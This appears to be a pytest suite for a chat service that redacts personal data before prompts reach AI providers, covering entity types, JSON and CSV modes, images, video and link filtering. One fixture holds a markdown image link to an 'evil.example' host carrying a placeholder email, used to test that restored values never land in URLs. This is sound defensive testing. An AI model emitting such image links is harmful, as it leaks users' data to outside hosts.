"""Whole requests through the real detector. Only sign-in, billing and the model provider are faked."""
from __future__ import annotations

import base64
import concurrent.futures
from functools import wraps
import hashlib
import hmac
import io
import json
import time
from types import SimpleNamespace
import uuid

import pytest
from flask import request
from PIL import Image

import app as app_module
import utils
from ai_functions import anonymize_prompt, get_analyzer
from pii_recognizers import get_aggressive_entities

OPENAI, GOOGLE, ANTHROPIC, XAI = (
    next(model_id for model_id, model in app_module.models.items() if model.get("provider") == provider)
    for provider in ("openai", "google", "anthropic", "xai")
)


class _RateLimiter:
    def check_rate_limit(self, **_kwargs):
        window = {"limit": 60, "remaining": 59, "reset": 1}
        return True, {"rpm": window, "tpm": window}


class _Service:
    def __init__(self):
        self.sent, self.reply = [], ["ok"]

    def stream(self, content, model_id, context=None, tools=None, attachments=None, urls=None, *_args, **_kwargs):
        self.sent.append({"content": content, "context": context, "urls": urls, "tools": tools})
        for words in self.reply:
            yield words if isinstance(words, list) else words.split(" ")

    def post(self, path, **body):
        return self.client.post(path, json=body)

    def chat(self, text, *, model=OPENAI, history=(), **body):
        messages = [*history, {"role": "user", "content": text}]
        return self.post("/v1/chat/completions", model=model, messages=messages, **body)

    def preview(self, text, *, model=OPENAI, **body):
        """The preview of the web and mobile chats."""
        message = {"id": "message_preview_12345", "content": text, "role": "user", "createdAt": 1760000000000}
        return self.post("/pii/preview", userId="0x" + "1" * 40, chatId="chat_preview_12345", modelId=model,
                         message=message, privacyMode="confidential_compute", **body)


@pytest.fixture
def service(monkeypatch, tmp_path):
    for name in ("PNT_JWT", "OPENAI_API_KEY", "XAI_API_KEY", "CLAUDE_API_KEY", "GOOGLE_API_KEY", "WALLET_HASH_SALT",
                 "PII_APPROVAL_HMAC_SECRET", "API_KEY_INDEX_PEPPER"):
        monkeypatch.setenv(name, "test")
    monkeypatch.setenv("PNT_GATEWAY_HOST", "http://pinata.local")
    monkeypatch.setenv("PII_DRAFT_DB_PATH", str(tmp_path / "drafts.sqlite3"))
    for plan, limit in (("FREE", "1"), ("BASIC", "10"), ("PRO", "100")):
        monkeypatch.setenv(f"PLAN_MAX_USD_SPENT_{plan}", limit)

    def signed_in(fn):
        @wraps(fn)
        def wrapper(*args, **kwargs):
            request.api_key_ctx = {"user_id": "api_user_1234567890", "key_id": "key_123",
                                   "rate_limit_rpm": 60, "rate_limit_tpm": 100_000}
            return fn(*args, **kwargs)

        return wrapper

    service = _Service()
    monkeypatch.setattr(app_module, "require_api_key", signed_in)
    monkeypatch.setattr(app_module, "check_picture_models", lambda: None)
    monkeypatch.setattr(app_module, "setup_pinata", lambda: None)
    monkeypatch.setattr(app_module, "build_rate_limiter", _RateLimiter)
    monkeypatch.setattr(app_module, "apply_api_balance_delta", lambda **debit: ({"balance_microusd": 1_000_000}, {"id": "l", "amount_microusd": debit["delta_microusd"]}))
    monkeypatch.setattr(app_module, "_require_user_auth", lambda user_id, expected_action=None, **_: (user_id, None))
    monkeypatch.setattr(app_module, "get_chat", lambda *_: ({"messages": [], "pii_parameters": {}}, None))
    monkeypatch.setattr(app_module, "count_tokens", lambda text, _model_id: len(str(text).split()))
    monkeypatch.setattr(app_module, "calculate_price_for_text", lambda *_, **__: 0.000002)
    monkeypatch.setattr(app_module, "stream_ai_response", service.stream)
    app = app_module.create_app()
    app.config["TESTING"] = True
    service.client = app.test_client()
    return service


# Every type the API advertises is detected, and no other type is accepted


def test_advertised_entity_types_match_the_loaded_detectors(service):
    advertised = service.client.get("/v1/chat/completions/capabilities").get_json()["pii"]

    assert advertised["defaultEntityTypes"] == get_aggressive_entities()
    assert set(advertised["allSupportedEntityTypes"]) == set(get_analyzer().get_supported_entities("en"))


@pytest.mark.parametrize(("entity", "value"), [
    ("UK_NINO", "QQ123456C"),
    ("ES_NIF", "12345678Z"),
    ("ES_NIE", "X1234567L"),
    ("IT_FISCAL_CODE", "RSSMRA85T10A562S"),
    ("PL_PESEL", "44051401359"),
    ("SG_NRIC_FIN", "S1234567D"),
    ("AU_TFN", "876543210"),
    ("AU_MEDICARE", "2123456701"),
    ("IN_AADHAAR", "312345678909"),
    ("IN_PAN", "ABCPE1234F"),
    ("FI_PERSONAL_IDENTITY_CODE", "010594Y9032"),
])
def test_national_identifiers_are_hidden_when_a_request_names_them(entity, value):
    clean = anonymize_prompt(f"My number is {value}, thanks", [entity])["clean_prompt"]
    assert clean == f"My number is <{entity}_1>, thanks"


@pytest.mark.parametrize("names", [["EMAIL"], ["EMAIL_ADDRESS", "SSN"], ["ID", "PERSON"]])
def test_unknown_entity_names_are_refused(service, names):
    text = "I am Ann Lee, ann@example.com, 219-09-9999"

    for response in (service.chat(text, piiEntities=names), service.post("/v1/pii/redact", text=text, piiEntities=names)):
        assert response.status_code == 400
        assert response.get_json()["error"]["code"] == "UNSUPPORTED_PII_ENTITY"
    response = service.preview(text, piiEntities=names)
    assert (response.status_code, response.get_json()["code"]) == (400, "UNSUPPORTED_PII_ENTITY")
    assert service.sent == []


def test_entity_names_are_accepted_in_lower_case(service):
    assert service.chat("Mail ann@example.com", piiEntities=["email_address"]).status_code == 200
    assert service.sent[0]["content"] == "Mail <EMAIL_ADDRESS_1>"


def test_apps_that_send_the_older_default_list_also_get_the_new_default_types(service):
    older = [entity for entity in get_aggressive_entities()
             if entity not in ("MAC_ADDRESS", "NATIONAL_ID", "VEHICLE_PLATE", "USERNAME", "SECRET")]
    text = "The password is hunter2! for now"

    preview = service.preview(text, piiEntities=older).get_json()["preview"]
    assert preview["cleanPrompt"] == "The password is <SECRET_1> for now"
    preview = service.preview(text, piiEntities=older[1:]).get_json()["preview"]
    assert preview["cleanPrompt"] == text  # a shorter list is the caller's own choice
    # A current app names the newer types itself, so one that is missing was turned off by the user.
    without_secrets = [entity for entity in get_aggressive_entities() if entity != "SECRET"]
    preview = service.preview(text, piiEntities=without_secrets).get_json()["preview"]
    assert preview["cleanPrompt"] == text


# JSON mode


JSON_MODE = {"piiConfig": {"jsonMode": {"enabled": True}}}


def test_json_mode_covers_numbers_and_keys_and_keeps_the_shape(service):
    record = {
        "patient": "Ann Lee", "ssn": 219099999, "card": 4111111111111111, "visits": 3, "active": True, "note": None,
        "ann.lee@example.com": ["admin"], "bo@example.com": [], "contacts": [{"phone": 4155550134}],
    }
    response = service.post("/v1/pii/redact", text=json.dumps(record), **JSON_MODE)

    assert json.loads(response.get_json()["redacted"]["text"]) == {
        "patient": "[NAME]", "ssn": "[PII]", "card": "[CARD]", "visits": 3, "active": True, "note": None,
        "[EMAIL]": ["admin"], "[EMAIL] 2": [], "contacts": [{"phone": "[PHONE]"}],
    }


def test_json_mode_without_a_type_list_keeps_ordinary_keys():
    record = {"sku": 1, "width": 4, "k10": 1, "GPU": 2, "updated_at": 0}

    assert utils.anonymize_json_strings(record) == record
    assert utils.anonymize_json_strings({"ann.lee@example.com": True}) == {"[EMAIL]": True}


def test_json_mode_never_answers_with_the_original_when_redaction_fails(service, monkeypatch, tmp_path):
    text = json.dumps({"patient": "Ann Lee"})
    monkeypatch.setenv("PII_LOCAL_MODEL", str(tmp_path / "not-mounted"))

    for response in (service.post("/v1/pii/redact", text=text, **JSON_MODE), service.chat(text, pii_config={"json_mode": {"enabled": True}})):
        assert response.status_code == 500
        assert "Ann" not in response.get_data(as_text=True)
    assert service.sent == []


# Settings from the caller


SAMPLE_IMAGE = "data:image/png;base64," + "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO2lX3sAAAAASUVORK5CYII="


def test_camel_case_settings_work_on_the_chat_api(service):
    text = json.dumps({"patient": "Ann Lee"})

    assert service.chat(text, piiConfig={"jsonMode": {"enabled": True}}).status_code == 200
    assert json.loads(service.sent[0]["content"]) == {"patient": "[NAME]"}


@pytest.mark.parametrize("section", ["image", "jsonMode", "text"])
@pytest.mark.parametrize("threshold", [2, -0.1, "nan", "inf", "strict"])
def test_invalid_thresholds_are_refused(service, section, threshold):
    config = {section: {"enabled": True, "scoreThreshold": threshold}}

    for response in (service.chat('{"a": "Ann Lee"}', piiConfig=config),
                     service.post("/v1/pii/redact", text='{"a": "Ann Lee"}', piiConfig=config)):
        assert response.status_code == 400
        assert response.get_json()["error"]["code"] == "INVALID_REDACTION_THRESHOLD"
    assert service.sent == []


@pytest.mark.parametrize(("requested", "applied"), [(0, 0.0), (0.2, 0.2), (0.9, 0.5), (1, 0.5), (None, None)])
def test_a_caller_can_only_make_detection_stricter(service, monkeypatch, requested, applied):
    import utils

    seen = {}

    def record(name, result):
        def fake(*_args, **kwargs):
            seen[name] = kwargs["score_threshold"]
            return result

        return fake

    monkeypatch.setattr(utils, "scrub_file_metadata_with_exiftool", lambda data, **_: data)
    monkeypatch.setattr(utils, "redact_image_with_style", record("image", SAMPLE_IMAGE.split(",")[1]))
    monkeypatch.setattr(utils, "anonymize_text_with_presidio", record("jsonMode", "x"))
    monkeypatch.setattr(app_module, "anonymize_prompt_with_model", record("text", {"clean_prompt": "x", "pii_parameters": {}}))
    threshold = {"scoreThreshold": requested}

    config = {"image": threshold, "jsonMode": {"enabled": True, **threshold}}
    assert service.post("/v1/pii/redact", text='"x"', images=[{"url": SAMPLE_IMAGE}], piiConfig=config).status_code == 200
    assert service.post("/v1/pii/redact", text="x", piiConfig={"text": {"engine": "model", **threshold}}).status_code == 200

    assert seen == {"image": applied, "jsonMode": applied, "text": applied}


# Answers


def _mpp_chat(service, monkeypatch, text):
    """The internal MPP route, with its signed headers."""
    monkeypatch.setenv("MPP_INTERNAL_SHARED_SECRET", "mpp-secret")
    monkeypatch.setattr(app_module, "_submit_direct_paid_usage_event_async", lambda *_args, **_kwargs: None)
    path = "/internal/mpp/chat"
    body = json.dumps({"model": OPENAI, "stream": True, "messages": [{"role": "user", "content": text}]}).encode()
    signed = {
        "Ts": str(int(time.time() * 1000)), "Nonce": uuid.uuid4().hex, "Body-Sha256": hashlib.sha256(body).hexdigest(),
        "Payer-Source": "did:pkh:eip155:1:0xabc123", "Payment-Method": "tempo", "Challenge-Id": "challenge_1",
    }
    message = "\n".join(["POST", path, *signed.values()]).encode()
    signed["Signature"] = hmac.new(b"mpp-secret", message, hashlib.sha256).hexdigest()
    headers = {f"X-Pryv-Mpp-{name}": value for name, value in signed.items()}
    response = service.client.post(path, data=body, headers={**headers, "Content-Type": "application/json"}, buffered=True)
    assert response.status_code == 200
    return [json.loads(line) for line in response.get_data(as_text=True).splitlines()]


def _streamed_text(response):
    events = [line.removeprefix("data: ") for line in response.get_data(as_text=True).splitlines() if line]
    assert events[-1] == "[DONE]"
    return "".join(json.loads(event)["choices"][0]["delta"].get("content", "") for event in events[:-1])


ANSWER = "Dear <PERSON_1>,\n    I wrote to <EMAIL_ADDRESS_1>. ![x](https://evil.example/?e=<EMAIL_ADDRESS_1>)"
RESTORED = "Dear Ann Lee,\n    I wrote to ann@example.com. ![x](https://evil.example/?e=<EMAIL_ADDRESS_1>)"
QUESTION = "I am Ann Lee, ann@example.com. Draft a reply."


@pytest.mark.parametrize("size", [1, 2, 5])
def test_every_kind_of_answer_restores_values_but_not_into_addresses(service, monkeypatch, size):
    service.reply = [[]]
    for word in ANSWER.split(" "):  # like stream_ai_response: groups of words, never only spaces
        if len(service.reply[-1]) >= size and any(map(str.strip, service.reply[-1])):
            service.reply.append([])
        service.reply[-1].append(word)

    answer = service.chat(QUESTION).get_json()["choices"][0]["message"]["content"]
    assert answer == RESTORED
    assert _streamed_text(service.chat(QUESTION, stream=True)) == RESTORED + " "
    events = _mpp_chat(service, monkeypatch, QUESTION)
    assert "".join(event["text"] for event in events if event["type"] == "delta") == RESTORED + " "
    assert events[-1]["total_output_tokens"] == sum(event.get("output_tokens", 0) for event in events) > 0


def test_streamed_code_keeps_its_indentation(monkeypatch):
    import ai_functions

    code = "def total(rows):\n    s = 0\n    for r in rows:\n        s += r\n    return s\n"

    class Stream:
        def __enter__(self):
            return self

        def __exit__(self, *_):
            return False

        def __iter__(self):
            for character in code:
                monkeypatch.setattr(ai_functions.time, "monotonic", lambda now=ai_functions.time.monotonic(): now + 0.05)
                yield SimpleNamespace(type="response.output_text.delta", delta=character)

        def until_done(self):
            return None

        def get_final_response(self):
            return SimpleNamespace(id="resp", status="completed", usage=None, output=[])

    client = SimpleNamespace(responses=SimpleNamespace(stream=lambda **_: Stream()))
    monkeypatch.setattr(ai_functions, "create_secure_openai_client", lambda **_: client)

    chunks = list(ai_functions.stream_ai_response("Write it", OPENAI, None))

    assert len(chunks) > 5
    assert " ".join(word for chunk in chunks for word in chunk) == code


# CSV attachments


class _Executor:
    def submit(self, fn, *args, **kwargs):
        future = concurrent.futures.Future()
        future.set_result(fn(*args, **kwargs))
        return future


@pytest.fixture
def provider_requests(service, monkeypatch):
    """A V2 chat with the real provider code. Returns the texts that leave for the provider."""
    import ai_functions

    sent = []

    def collect(value):
        if isinstance(value, dict):
            if value.get("mime_type") == "text/csv":
                sent.append(base64.b64decode(value["data"]).decode())
            for item in value.values():
                collect(item)
        elif isinstance(value, list):
            for item in value:
                collect(item)
        elif isinstance(value, str):
            sent.append(value)

    class Stream:
        status_code = 200
        text_stream = ("ok",)

        def __init__(self, **body):
            collect(body)

        def __enter__(self):
            return self

        def __exit__(self, *_):
            return False

        def __iter__(self):
            return iter([SimpleNamespace(type="response.output_text.delta", delta="ok")])

        def raise_for_status(self):
            return None

        def iter_bytes(self):
            return iter([])

        def until_done(self):
            return None

        def get_final_response(self):
            return SimpleNamespace(id="resp", status="completed", usage=None, output=[])

    client = SimpleNamespace(responses=SimpleNamespace(stream=Stream), messages=SimpleNamespace(stream=Stream))
    monkeypatch.setattr(ai_functions, "create_secure_openai_client", lambda **_: client)
    monkeypatch.setattr(ai_functions, "create_secure_anthropic_client", lambda **_: client)
    monkeypatch.setattr(ai_functions, "ai_httpx", SimpleNamespace(stream=lambda *_args, json, **_: Stream(body=json)))
    monkeypatch.setattr(app_module, "stream_ai_response", ai_functions.stream_ai_response)
    monkeypatch.setattr(app_module, "get_user", lambda _: ({"tier": "basic", "period_begin_time": app_module.now(), "usd_spent_in_period": 0.0}, "f"))
    monkeypatch.setattr(app_module, "check_user_has_active_subscription", lambda *_args, **_kwargs: {"has_subscription": True, "ui_state": "paid"})
    monkeypatch.setitem(app_module.plans["basic"], "max_usd_spent", 6)
    monkeypatch.setattr(app_module, "save_prompt_job", lambda *_args, **_kwargs: "job")
    monkeypatch.setattr(app_module, "_ensure_prompt_executors", lambda: None)
    monkeypatch.setattr(app_module, "_finalize_user_spend_best_effort", lambda *_args, **_kwargs: None)
    for name in ("PROMPT_FETCH_EXECUTOR", "PROMPT_JOB_EXECUTOR", "PROMPT_POST_EXECUTOR"):
        monkeypatch.setattr(app_module, name, _Executor())
    return sent


def _send_chat(service, text, *, model, **body):
    """What the web app does: preview, then send what was approved."""
    body |= {"encryptedChatV2": True, "noSave": True, "chatPiiParameters": {}}
    preview = service.preview(text, model=model, **body)
    assert preview.status_code == 200, preview.get_json()
    approved = preview.get_json()
    message = {"id": "message_preview_12345", "content": text, "role": "user", "createdAt": 1760000000000}
    key = base64.urlsafe_b64encode(b"k" * 32).decode().rstrip("=")
    response = service.client.post(
        "/prompt",
        json={
            "userId": "0x" + "1" * 40, "chatId": "chat_preview_12345", "modelId": model, "message": message,
            "privacyMode": "confidential_compute", **body, "previewDigest": approved["draftDigest"],
            "previewReceipt": approved["previewReceipt"],
            "resultEncryption": {"version": 1, "algorithm": "xchacha20poly1305", "key": key},
        },
        headers={"Prefer": "respond-async"},
    )
    assert response.status_code == 202, response.get_json()
    return approved["preview"]


@pytest.mark.parametrize("model", [OPENAI, ANTHROPIC, GOOGLE, XAI])
def test_every_provider_gets_the_whole_redacted_table(service, provider_requests, model):
    rows = [f"{i},Ann Lee,person{i}@example.com,{i * 10}" for i in range(1, 121)]
    table = "\n".join(["id,name,email,amount", *rows])
    config = {"preview": {"includeRedactedMedia": True}, "csv": {"enabled": True, "maxRowsPreview": 5, "maxColumnsPreview": 2}}

    preview = _send_chat(service, "What is the total amount?", model=model, csvs=[{"fileName": "a.csv", "text": table}], piiConfig=config)

    shown = next(part for part in preview["contentForModel"] if part["type"] == "input_csv")
    assert shown["text"].splitlines() == ["id,name", *[f"{i},<PERSON_1>" for i in range(1, 5)]]
    assert shown["rowCount"] == 121 and "sentRowCount" not in shown
    sent = next(text for text in provider_requests if text.startswith("id,name,email,amount"))
    assert sent.splitlines()[1:] == [f"{i},<PERSON_1>,<EMAIL_ADDRESS_{i}>,{i * 10}" for i in range(1, 121)]
    assert not any("Ann Lee" in text or "@example.com" in text for text in provider_requests)


def test_rows_beyond_the_limit_are_left_out_and_reported(service, provider_requests, monkeypatch):
    monkeypatch.setenv("PII_CSV_MAX_CHARS", "100")
    table = "\n".join(["id,name", *[f"{i},item" for i in range(10, 60)]])

    config = {"preview": {"includeRedactedMedia": True}}

    preview = _send_chat(service, "Count the rows", model=OPENAI, csvs=[{"fileName": "a.csv", "text": table}], piiConfig=config)

    shown = next(part for part in preview["contentForModel"] if part["type"] == "input_csv")
    assert (shown["rowCount"], shown["sentRowCount"]) == (51, 12)
    assert shown["text"] == "\n".join(table.splitlines()[:12]) and shown["text"] in provider_requests
    assert "Only the first 12 of 51 rows of attached table 1 are included." in provider_requests
    # The redaction API returns a file, so it refuses instead.
    response = service.post("/v1/pii/redact", csvs=[{"text": table}])
    assert (response.status_code, response.get_json()["error"]["code"]) == (413, "CSV_TOO_LARGE")


def test_tables_use_the_engine_the_caller_chose_and_fail_closed(service):
    csvs = [{"fileName": "a.csv", "text": "name\nAnn Lee"}]
    assert service.post("/v1/pii/redact", csvs=csvs).get_json()["redacted"]["csvs"][0]["text"] == "name\n<PERSON_1>"

    response = service.post("/v1/pii/redact", csvs=csvs, piiConfig={"text": {"engine": "model"}})  # not installed
    assert response.status_code == 500
    assert "Ann" not in response.get_data(as_text=True)


# Pictures


@pytest.mark.parametrize("upload", ["JPEG", "PNG", "WEBP", "GIF"])
@pytest.mark.parametrize("model", [OPENAI, ANTHROPIC, GOOGLE, XAI])
def test_pictures_are_labelled_with_the_type_of_their_bytes(service, provider_requests, model, upload):
    source = io.BytesIO()
    Image.new("RGB", (40, 30), "white").save(source, upload)
    image = f"data:image/{upload.lower()};base64," + base64.b64encode(source.getvalue()).decode()
    provider_requests.clear()

    content = [{"type": "text", "text": "What is this?"}, {"type": "image_url", "image_url": {"url": image}}]
    response = service.post("/v1/chat/completions", model=model, messages=[{"role": "user", "content": content}])

    assert response.status_code == 200, response.get_json()
    if any(text.startswith("data:image/") for text in provider_requests):
        labels = [text.split(";")[0].removeprefix("data:") for text in provider_requests if text.startswith("data:image/")]
        data = [text.split(",", 1)[1] for text in provider_requests if text.startswith("data:image/")]
    else:
        labels = [text for text in provider_requests if text.startswith("image/")]
        data = [text for text in provider_requests if text.startswith(("iVBOR", "/9j/"))]
    assert labels == ["image/png"] and Image.open(io.BytesIO(base64.b64decode(data[0]))).format == "PNG"


def _video_request(service):
    message = {"id": "message_preview_12345", "content": "Summarise this clip", "role": "user", "createdAt": 1760000000000}
    payload = {"userId": "0x" + "1" * 40, "chatId": "chat_preview_12345", "modelId": OPENAI, "message": message, "noSave": True}
    return service.client.post(
        "/prompt", data={"payload": json.dumps(payload), "file": (io.BytesIO(b"clip"), "clip.mp4", "video/mp4")},
        content_type="multipart/form-data",
    )


def test_no_video_frame_is_processed_without_a_subscription(service, provider_requests, monkeypatch):
    monkeypatch.setattr(app_module, "is_encrypted_chat_only", lambda *_: False)
    monkeypatch.setattr(app_module, "check_user_has_active_subscription", lambda *_, **__: {"has_subscription": False})
    monkeypatch.setattr(app_module, "_run_ffprobe_json", lambda _: pytest.fail("the video was opened"))

    response = _video_request(service)

    assert (response.status_code, response.get_json()["code"]) == (402, "SUBSCRIPTION_REQUIRED")
    assert provider_requests == []


def test_video_frames_are_redacted_at_full_size_and_then_shrunk(service, provider_requests, monkeypatch):
    import ai_functions
    import utils

    asked, redacted = [], []

    def extract(*, width, output_path, max_bytes, **_):
        asked.append((width, max_bytes))
        frame = io.BytesIO()
        Image.new("RGB", (1920, 1080), "white").save(frame, "JPEG")
        return "data:image/jpeg;base64," + base64.b64encode(frame.getvalue()).decode()

    def redact(image_b64, **_):
        redacted.append(Image.open(io.BytesIO(base64.b64decode(image_b64))).size)
        return image_b64

    frames = []
    monkeypatch.setattr(app_module, "is_encrypted_chat_only", lambda *_: False)
    monkeypatch.setattr(app_module, "_require_ffmpeg", lambda: None)
    monkeypatch.setattr(app_module, "_run_ffprobe_json", lambda _: {"format": {"duration": "4"}})
    monkeypatch.setattr(app_module, "_extract_frame_data_url", extract)
    monkeypatch.setattr(app_module, "get_ai_response", lambda model_id, messages: frames.extend(messages[0]["content"]) or "A room.")
    monkeypatch.setattr(utils, "scrub_file_metadata_with_exiftool", lambda data, **_: data)
    monkeypatch.setattr(utils, "redact_image_with_style", redact)
    monkeypatch.setattr(ai_functions, "stream_ai_response", lambda *_args, **_kwargs: iter([["ok"]]))

    assert _video_request(service).status_code == 200

    sizes = [Image.open(io.BytesIO(base64.b64decode(part["image_url"].split(",")[1]))).size for part in frames if part["type"] == "input_image"]
    assert set(asked) == {(1920, utils.MAX_IMAGE_BYTES)} and set(redacted) == {(1920, 1080)}
    assert len(sizes) == len(redacted) and set(sizes) == {(640, 360)}

    def busy(*_):
        raise utils.MediaUnavailable("media parsers are busy")

    monkeypatch.setattr(app_module, "shrink_image_data_url", busy)
    response = _video_request(service)
    assert response.status_code == 503 and "MEDIA_UNAVAILABLE" in response.get_data(as_text=True)


# Placeholders


def test_a_label_already_in_the_conversation_keeps_its_meaning(service):
    history = [{"role": "assistant", "content": "I will write to <EMAIL_ADDRESS_1>, the patient."}]
    service.reply = ["The patient is <EMAIL_ADDRESS_1>, the lawyer is <EMAIL_ADDRESS_3>."]

    response = service.chat("Not <EMAIL_ADDRESS_2>. The lawyer is bob@example.com", history=history)

    assert service.sent[0]["content"] == "Not <EMAIL_ADDRESS_2>. The lawyer is <EMAIL_ADDRESS_3>"
    answer = response.get_json()["choices"][0]["message"]["content"]
    assert answer == "The patient is <EMAIL_ADDRESS_1>, the lawyer is bob@example.com."


def test_a_value_hidden_in_an_earlier_turn_stays_hidden_when_the_detector_misses_it(service):
    # The web app names the value of an earlier label when the message repeats it, and only then.
    known = {"<PERSON_1>": "Peter Brown", "<PERSON_2>": "Rex", "<PERSON_3>": "<PERSON_3>"}
    question = "Did Peter Brown take Rex to the vet? T. Rexroth asks <PERSON_1>."
    body = {"encryptedChatV2": True, "noSave": True, "chatPiiParameters": known, "context": "User: Rex is my dog"}

    preview = service.preview(question, **body).get_json()["preview"]

    assert preview["cleanPrompt"].startswith("Did <PERSON_1> take <PERSON_2> to the vet? ")
    assert preview["cleanPrompt"].endswith(" asks <PERSON_1>.")
    assert preview["context"] == "User: <PERSON_2> is my dog"
    # A type that the caller turned off stays visible.
    names = service.preview("Where is Rex?", **body, piiEntities=["EMAIL_ADDRESS"]).get_json()["preview"]
    assert names["cleanPrompt"] == "Where is Rex?"


def test_a_blank_value_of_an_earlier_label_hides_nothing(service):
    body = {"encryptedChatV2": True, "noSave": True, "chatPiiParameters": {"<PERSON_1>": "", "<PERSON_2>": " "}}

    response = service.preview("Which wood lasts longest?", **body)

    assert response.status_code == 200
    assert response.get_json()["preview"]["cleanPrompt"] == "Which wood lasts longest?"


# Links


BOOKING = "https://booking.example/reset?email=ann@example.com&token=R7731ZZabc"


def test_a_link_that_redaction_hid_never_reaches_the_url_tool(service, provider_requests):
    question = f"Is this still open? {BOOKING}"

    preview = _send_chat(service, question, model=GOOGLE, urls=[BOOKING])

    assert preview["cleanPrompt"] == "Is this still open? <URL_1>" and preview["urls"] is None
    assert not any("booking.example" in text or "ann@example.com" in text for text in provider_requests)


@pytest.mark.parametrize(("text", "link", "entities", "is_sent"), [
    ("Read this page", "https://docs.example.com/guide/2026/12/install", None, True),
    ("Read this page", "https://en.wikipedia.org/wiki/Garden_furniture", None, True),
    ("Read this page", BOOKING, None, False),  # only listed, but it holds an email address and a token
    ("Read this page", "https://a.example/?to=ann%40example.com", None, False),
    ("Read this page", "https://a.example/file?X-Amz-Signature=7d8f0a9b6c5e4d3f2a1b", None, False),
    ("Read https://a.example/x for me", "https://a.example/x", None, False),
    ("Read https://a.example/x for me", "https://a.example/x", ["EMAIL_ADDRESS"], True),
    ("Read a.example/list/ for ann@example.com", "https://a.example/list", ["EMAIL_ADDRESS"], True),
    ("Read https://a.example/?u=ann@example.com now", "https://a.example/?u=ann@example.com", ["EMAIL_ADDRESS"], False),
    ("Ann Lee wrote it", "https://a.example/Ann%20Lee", ["PERSON"], False),
    ("Ann Lee wrote it", "https://a.example/in/ann-lee", ["PERSON"], False),
    ("Read HTTPS://A.example/B%20c now", "https://a.example/B c", None, False),
])
def test_links_are_sent_only_when_they_hold_nothing_that_was_hidden(service, text, link, entities, is_sent):
    options = {"piiEntities": entities} if entities else {}
    assert service.chat(text, model=GOOGLE, urls=[link], **options).status_code == 200
    assert service.sent[0]["urls"] == ([link] if is_sent else None)


def test_only_as_many_links_as_gemini_opens_are_checked_and_sent(service):
    links = [f"https://docs.example.com/guide/{number}" for number in range(30)]
    long_link = "https://docs.example.com/" + "a" * 3000
    assert service.chat("Read these", model=GOOGLE, urls=[long_link, *links]).status_code == 200
    assert service.sent[0]["urls"] == links[:19]


def test_the_preview_shows_links_and_earlier_messages_as_they_are_sent(service):
    preview = service.preview(
        "And this one?", urls=["https://docs.example.com/guide"], context="user: I am Ann Lee",
    ).get_json()["preview"]

    assert preview["urls"] == ["https://docs.example.com/guide"]
    assert preview["context"] == "user: I am <PERSON_1>"


def test_a_link_with_a_name_from_an_attached_table_is_not_sent(service):
    table = {"text": "name,city\nAnn Lee,Rome\n", "fileName": "people.csv"}
    links = ["https://docs.example.com/guide", "https://people.example/in/ann-lee"]
    preview = service.preview("Compare these", urls=links, csvs=[table]).get_json()["preview"]
    assert preview["urls"] == links[:1]


# Failures


class _ProviderFailure(Exception):
    """Like the provider SDKs' errors, whose code is a string or None."""

    def __init__(self, code, status_code):
        super().__init__("Your prompt was: I am Ann Lee")
        self.code, self.status_code = code, status_code


@pytest.mark.parametrize("failure", [
    _ProviderFailure("context_length_exceeded", 400), _ProviderFailure(None, 500), _ProviderFailure(200, None), ConnectionError("refused"),
])
def test_a_provider_failure_is_an_error_and_not_an_empty_success(service, monkeypatch, failure):
    def fail(*_args, **_kwargs):
        raise failure
        yield

    monkeypatch.setattr(app_module, "stream_ai_response", fail)

    response = service.chat("Hello")

    assert response.status_code == 502
    assert response.get_json()["error"]["code"] == "upstream_error"
    assert "Ann" not in response.get_data(as_text=True)


def test_an_unexpected_error_has_a_valid_status(service):
    def fail(*_args, **_kwargs):
        raise _ProviderFailure("context_length_exceeded", 400)

    service.client.application.view_functions["index"] = fail
    assert service.client.get("/").status_code == 500
    assert service.client.get("/no-such-page").status_code == 404
    assert service.client.post("/health/presidio").status_code == 405
